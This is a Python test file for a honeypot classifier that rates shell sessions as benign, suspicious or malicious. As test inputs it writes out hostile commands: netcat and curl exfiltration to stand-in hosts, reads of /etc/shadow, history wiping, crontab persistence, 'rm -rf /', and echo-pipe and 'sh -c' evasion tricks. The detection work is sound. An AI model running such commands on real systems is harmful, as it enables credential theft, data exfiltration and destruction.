"""Session disposition: is this a good guy or not?

The point of these tests is not that the indicator table is exhaustive — it is that the
ESTIMATOR behaves the way an analyst does. Three properties matter and each is asserted
directly:

1. a read is not a write (`crontab -l` is reconnaissance, `crontab -e` is persistence);
2. the posture is set by the WORST thing seen and never relaxes, so thirty `ls` commands
   cannot dilute one credential read;
3. a session that only ever reads is reported benign, and one that touches the credential
   store is not.
"""

from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from gnsr.honeypot.disposition import (  # noqa: E402
    INDICATOR_SEVERITY,
    POSTURES,
    SessionDisposition,
    indicators_for,
    posture_for,
    severity_of,
)

BENIGN_ADMIN = [
    "uptime", "df -h", "systemctl status nginx", "tail -20 /var/log/syslog",
    "ls /var/www", "journalctl -u nginx -n 50",
]
ATTACK_CHAIN = [
    "whoami", "ls -la /root", "ps aux", "cat /etc/passwd",
    "find / -perm -4000 -type f", "cat /etc/shadow", "crontab -e",
    'bash -c "cat /etc/passwd | nc 10.0.0.5 4444"', "history -c",
]


def _run(commands: list[str]) -> SessionDisposition:
    disposition = SessionDisposition()
    for command in commands:
        disposition.observe(command)
    return disposition


# --- reads are not writes ----------------------------------------------------
def test_a_listing_is_not_a_write() -> None:
    """`crontab -l` reads the schedule; `crontab -e` writes one.

    The first version of the persistence pattern matched `crontab \\S+`, which swallowed
    `-l` and labelled a listing as a write — the exact read-versus-write confusion the module
    exists to prevent, and one that would have made every curious admin look hostile.
    """
    assert indicators_for("crontab -l") == ["service_probe"]
    assert indicators_for("crontab -e") == ["persistence"]
    assert indicators_for("crontab /tmp/newjob") == ["persistence"]
    assert indicators_for("systemctl status nginx") == ["service_probe"]
    assert indicators_for("systemctl enable backup-agent") == ["persistence"]
    assert indicators_for("sudo -l") == ["privilege_recon"]
    assert indicators_for("sudo su -") == ["privilege_escalation"]


def test_a_setuid_sweep_is_privilege_reconnaissance() -> None:
    """Enumerating the escalation surface is not an escalation attempt, but it is not `ls`."""
    assert indicators_for("find / -perm -4000 -type f") == ["privilege_recon"]
    assert (INDICATOR_SEVERITY["privilege_recon"]
            < INDICATOR_SEVERITY["privilege_escalation"])


def test_read_only_commands_are_reconnaissance_not_execution() -> None:
    """`ps`, `df` and `cat` were reported as `execution` because they fell through to the
    generic family fallback. `execution` is severity 2, which was enough to push a plain
    `ps aux` into `suspicious` and made a benign admin session look hostile."""
    for command in ("ps aux", "df -h", "cat /etc/passwd", "ls -la", "whoami", "id",
                    "uname -a", "uptime", "ss -tulpn", "netstat -an"):
        assert indicators_for(command) == ["recon"], command


def test_curl_to_loopback_is_a_local_service_probe() -> None:
    """`curl localhost` reaches a service on THIS host, so it is not a download."""
    assert indicators_for("curl http://localhost/") == ["service_probe"]
    assert indicators_for("curl http://127.0.0.1/") == ["service_probe"]
    assert indicators_for("curl http://evil.example/x") == ["download"]


def test_upload_flags_are_exfiltration_not_download() -> None:
    """`curl -T` sends data out; `curl -O` pulls it in. The patterns are matched against a
    lowercased string, so an uppercase flag like `-T` only works with `re.I`."""
    assert indicators_for("curl -T /tmp/a.tgz http://evil/x") == ["exfiltration"]
    assert indicators_for("curl -d @/etc/passwd http://evil/x") == ["exfiltration"]
    assert indicators_for("curl -O http://evil/x.sh") == ["download"]
    assert indicators_for("unset HISTFILE") == ["anti_forensics"]


def test_a_pipe_to_a_network_sink_is_exfiltration() -> None:
    found = indicators_for('bash -c "cat /etc/passwd | nc 10.0.0.5 4444"')
    assert "exfiltration" in found


def test_severity_is_the_worst_indicator() -> None:
    assert severity_of([]) == 0
    assert severity_of(["recon"]) == 1
    assert severity_of(["recon", "credential_access"]) == 5


# --- the posture is set by the worst thing seen ------------------------------
def test_a_benign_admin_session_stays_benign() -> None:
    estimate = _run(BENIGN_ADMIN).estimate()
    assert estimate.posture == "benign"
    assert estimate.severity <= 1
    assert estimate.malice < 0.2
    assert any("read-only" in reason for reason in estimate.reasons)


def test_reconnaissance_alone_is_at_most_suspicious() -> None:
    """Curiosity is not hostility, but a setuid sweep is not `ls` either."""
    estimate = _run(["ls /", "whoami", "cat /etc/passwd", "sudo -l",
                     "find / -perm -4000 -type f"]).estimate()
    assert estimate.posture == "suspicious"
    assert estimate.malice < 0.5


def test_the_attack_chain_ends_malicious() -> None:
    estimate = _run(ATTACK_CHAIN).estimate()
    assert estimate.posture == "malicious"
    assert estimate.primary == "anti_forensics"
    assert "credential_access" in dict(estimate.indicators)


def test_the_posture_never_relaxes() -> None:
    """Thirty benign commands after a credential read must not dilute it.

    This is the property that distinguishes the disposition from the tactic posterior. The
    tactic decays because the attacker's PHASE changes; the disposition must not, because an
    attacker cannot un-read /etc/shadow.
    """
    disposition = _run(["cat /etc/shadow"])
    assert disposition.estimate().posture == "malicious"
    for _ in range(30):
        estimate = disposition.observe("ls -la")
    assert estimate.posture == "malicious"
    assert estimate.severity == 5
    assert estimate.malice > 0.9


def test_volume_cannot_drown_a_single_severe_act() -> None:
    """One credential read among 40 benign commands still reports malicious."""
    estimate = _run(["ls -la"] * 40 + ["cat /etc/shadow"]).estimate()
    assert estimate.posture == "malicious"


def test_the_posture_progresses_and_confidence_rises() -> None:
    disposition = SessionDisposition()
    seen: list[str] = []
    confidences: list[float] = []
    for command in ATTACK_CHAIN:
        estimate = disposition.observe(command)
        seen.append(estimate.posture)
        confidences.append(estimate.confidence)
    assert seen[0] == "benign"
    assert seen[-1] == "malicious"
    assert seen == sorted(seen, key=POSTURES.index), seen      # never goes backwards
    assert confidences == sorted(confidences), confidences     # never loses ground


def test_an_empty_session_is_benign_with_zero_confidence() -> None:
    estimate = SessionDisposition().estimate()
    assert estimate.posture == "benign"
    assert estimate.confidence == 0.0
    assert estimate.malice == 0.0
    assert estimate.reasons == ()
    assert estimate.summary() == "no commands observed"


# --- shape -------------------------------------------------------------------
def test_estimate_serialises_for_the_dashboard() -> None:
    payload = _run(ATTACK_CHAIN).estimate().as_dict()
    assert payload["posture"] == "malicious"
    assert payload["primary"] == "anti_forensics"
    assert payload["turns"] == len(ATTACK_CHAIN)
    assert isinstance(payload["indicators"], list)
    assert all(len(pair) == 2 for pair in payload["indicators"])
    assert payload["summary"].startswith("MALICIOUS")
    assert 0.0 <= payload["malice"] <= 1.0
    assert 0.0 <= payload["confidence"] <= 1.0


def test_the_estimate_is_deterministic() -> None:
    first = _run(ATTACK_CHAIN).estimate().as_dict()
    second = _run(ATTACK_CHAIN).estimate().as_dict()
    assert first == second


def test_reset_clears_the_session() -> None:
    disposition = _run(ATTACK_CHAIN)
    disposition.reset()
    estimate = disposition.estimate()
    assert estimate.posture == "benign"
    assert estimate.turns == 0
    assert estimate.indicators == ()


def test_family_fallback_only_when_the_text_says_nothing() -> None:
    """`family` is the coarsened lexical family, used only as a backstop. Text wins."""
    assert indicators_for("some-obscure-binary", family="credential_access") == \
        ["credential_access"]
    # The text says read-only, and a read-only command is NOT promoted by its family.
    assert indicators_for("cat /etc/shadow", family="discovery") == ["credential_access"]


def test_worst_posture_across_sessions() -> None:
    benign = _run(BENIGN_ADMIN).estimate()
    malicious = _run(["cat /etc/shadow"]).estimate()
    assert posture_for([benign, benign]) == "benign"
    assert posture_for([benign, malicious]) == "malicious"
    assert posture_for({"a": benign, "b": malicious}) == "malicious"


def test_blank_commands_contribute_nothing() -> None:
    assert indicators_for("") == []
    assert indicators_for("   ") == []


# --- inert text is not evidence --------------------------------------------------
def test_echoing_a_string_is_not_reading_the_file() -> None:
    """`echo 'cat /etc/shadow'` prints a string; it never opens the file.

    The severity patterns used to run over the whole command line, so a session that only
    ever echoed text was escalated to MALICIOUS on evidence that never executed. The surface
    itself answers this command with the literal `cat /etc/shadow` and runs nothing, so the
    classifier was contradicting the behaviour it describes.
    """
    for command in ("echo 'cat /etc/shadow'", 'echo "cat /etc/shadow"',
                    "printf '%s' 'cat /etc/shadow'", "printf 'cat /etc/shadow'"):
        found = indicators_for(command)
        assert "credential_access" not in found, command
        assert severity_of(found) < INDICATOR_SEVERITY["credential_access"], command


def test_a_comment_is_not_a_persistence_write() -> None:
    """`ls  # >> /etc/crontab` is a listing plus a comment; `shlex` drops the comment before
    the surface ever sees it, so the write never happened."""
    found = indicators_for("ls  # >> /etc/crontab")
    assert "persistence" not in found, found
    assert found == ["recon"], found
    # A `#` that is not at a word boundary is part of the word, not a comment.
    assert indicators_for("echo a#b") == ["execution"]


def test_a_substitution_inside_an_echo_still_executes() -> None:
    """`echo` ignores its text, but `$(...)` and backticks run before it prints. Blanking the
    whole argument would have hidden a real credential read."""
    assert "credential_access" in indicators_for("echo $(cat /etc/shadow)")
    assert "credential_access" in indicators_for("echo `cat /etc/shadow`")
    assert "credential_access" in indicators_for('echo "$(cat /etc/shadow)"')


def test_a_print_builtin_piped_into_a_shell_is_code_again() -> None:
    """`echo 'cat /etc/shadow' | sh` is the evasion the print-only rule would open.

    `echo` does not evaluate its argument — but the pipe does. Stripping the argument and
    stopping there would leave a payload the shell is about to run looking inert.
    """
    for command in ("echo 'cat /etc/shadow' | sh", "echo 'cat /etc/shadow' | bash"):
        assert "credential_access" in indicators_for(command), command


def test_a_quoted_payload_for_an_interpreter_is_still_evidence() -> None:
    """Quoting does not make code inert — the receiving program decides.

    `sh -c 'cat /etc/shadow'` runs. Blanking quoted text wholesale (the obvious fix for the
    echo false positive) would have turned every one of these from credential_access
    (severity 5, MALICIOUS) into a bare `execution` (severity 2, suspicious): an evasion any
    attacker types for free. This test exists because that regression is worse than the
    false positive it repairs.
    """
    for command in ("sh -c 'cat /etc/shadow'", "bash -c 'cat /etc/shadow'",
                    "eval 'cat /etc/shadow'", "python3 -c 'cat /etc/shadow'"):
        assert "credential_access" in indicators_for(command), command
    assert "persistence" in indicators_for("sh -c 'echo x >> /etc/crontab'")
    assert "impact" in indicators_for("bash -c 'rm -rf / --no-preserve-root'")
    # A quoted path is not a quoted program: `cat '/etc/shadow'` really reads the file.
    assert "credential_access" in indicators_for("cat '/etc/shadow'")
    assert "credential_access" in indicators_for('cat "/etc/shadow"')
